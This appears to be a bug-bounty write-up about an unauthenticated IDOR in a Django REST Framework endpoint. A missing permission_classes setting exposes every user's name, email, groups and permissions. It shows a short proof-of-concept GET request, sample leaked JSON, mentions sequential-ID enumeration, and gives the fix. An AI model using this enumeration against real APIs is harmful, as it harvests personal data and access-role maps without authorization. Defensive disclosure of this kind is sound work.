---
title: How I Found an Unauthenticated IDOR That Exposed Every User's PII and Access Roles
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Broken Access Control
- Django REST Framework
- HackerOne
- Pentesting
published: '2026-09-15'
free: true
author: Ishbarna Kafle
freedium_url: https://freedium-mirror.cfd/
---

# How I Found an Unauthenticated IDOR That Exposed Every User's PII and Access Roles

*Published Sep 15, 2026 · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up.

Everyone's chasing live targets. This time the find came from digging through an **archived repo** nobody had touched in months — no live environment to babysit, no WAF, no rate limits, just the code itself.

### Finding the Gap

The program ("example.com" here) listed the API repo as in-scope source, even archived. Reading through the permission views, `api/permission/views/user.py` stood out: the view class never sets `permission_classes`.

Why that matters in Django REST Framework: if a view skips `permission_classes` **and** the project's `settings.py` has no `DEFAULT_PERMISSION_CLASSES`, DRF falls back to `AllowAny`. `settings.py` had no default set either — so this view was wide open by accident.

The `retrieve` method just takes a raw `pk` from the URL and returns that user's full profile. No auth check, no ownership check, nothing.

### Proof of Concept

No token, no cookie, no login:

```http
GET /api/v1/permission/user/1/ HTTP/1.1
Host: localhost:8000
```

```json
{
  "user": {
    "username": "user.one",
    "email": "user.one@example.com",
    "first_name": "user",
    "last_name": "one"
  },
  "groups": [],
  "permissions": []
}
```

Bumping `pk` to `2` got worse:

```json
{
  "user": {
    "username": "user.two",
    "email": "user.two@example.com",
    "first_name": "user",
    "last_name": "two"
  },
  "groups": ["bureau_ao"],
  "permissions": [
    "bidding.add_bid",
    "bidding.change_bid",
    "bidding.view_bid",
    "position.add_position",
    "position.change_position"
  ]
}
```

Not just PII anymore — the endpoint tells you exactly which `pk` belongs to a privileged role and what that role can actually do. No need to guess which targets matter; the API hands that over directly.

A quick enumeration script looping through `pk` values confirmed it walks cleanly — no rate limiting, no anomaly detection, nothing blocking it. 15 accounts enumerated without a single hiccup.

**PoC flow** (diagram, reconstructed as text):

```text
PoC: Unauthenticated IDOR in Target API
api/permission/views/user.py — Missing permission_classes

  ATTACKER                    VULNERABLE ENDPOINT                    Database
  No auth token        GET /permission/..  ->  UserPermissionView       auth_user table
  No session cookie                             permission_classes=???  user_profile table
                                                 (defaults to AllowAny)        |
                                                 No DEFAULT_PERMISSION_CLASSES |
                                                           |          SELECT * FROM user --
                        <-- HTTP 200 OK + JSON ------------+

LEAKED DATA                                   SECURITY IMPACT
  { "user": {                                 1. PII Disclosure:
      "email": "user@example.com",               Full names, emails, usernames of every employee
      "first_name": "John",                   2. Access-Control Reconnaissance:
    },                                            Internal group + permission codenames exposed
    "groups": ["privileged_role"],            3. Account Enumeration:
    "permissions": [ ... ] }                     Iterate pk=1..N to map the entire user directory
                                               4. Privilege-Escalation Prep:
                                                  Known role names enable targeted follow-on attacks

ROOT CAUSE
  File: api/permission/views/user.py
  class UserPermissionView(FieldLimitableSerializerMixin, ViewSet):
      # MISSING: permission_classes = (IsAuthenticated,)
  DRF Default: AllowAny | settings.py: DEFAULT_PERMISSION_CLASSES absent
  CWE-284: Improper Access Control | CWE-200: Information Exposure
```

### Why This One Felt Bigger Than a Normal IDOR

- Full names, work emails, usernames for every employee — just by walking an integer.
- Group names + permission codenames leaked in the same response = a free RBAC map.
- A clean list of verified work emails = phishing/credential-stuffing material.
- For a government agency handling personnel data, this isn't just "oops, a PII leak" — it's a compliance problem too.

### The Fix

Small, as usual:

```python
from rest_framework.permissions import IsAuthenticated
from django.core.exceptions import PermissionDenied

class UserPermissionView(FieldLimitableSerializerMixin, ViewSet):
    permission_classes = (IsAuthenticated,)

    def retrieve(self, request, pk=None, format=None):
        profile = get_object_or_404(UserProfile, id=pk)
        if request.user != profile.user and not request.user.is_staff:
            raise PermissionDenied
        return Response(
            self.construct_return_object(profile.user),
            status=status.HTTP_200_OK,
        )
```

Just add the permission class plus an ownership check. That's it. Don't rely on a global `DEFAULT_PERMISSION_CLASSES` to save views that never declare their own — one missing line and the whole thing falls back to `AllowAny`.

### Reporting and Outcome

Reported through the program on HackerOne with source-code references, terminal output, an enumeration script, and the PoC diagram above.

A couple of days later, it was closed as a **Duplicate** — the same root cause (missing access-control config on `UserPermissionView`, unauthenticated access to `GET /api/v1/permission/user/{pk}/`, exposing names/emails/groups/permissions via sequential IDs) had already been reported about 6 months earlier.

The bug is real either way — someone just found it first. Not every finding turns into recognition or a bounty, but the bug doesn't stop being a bug just because it got closed as a dupe. Worth writing up anyway.
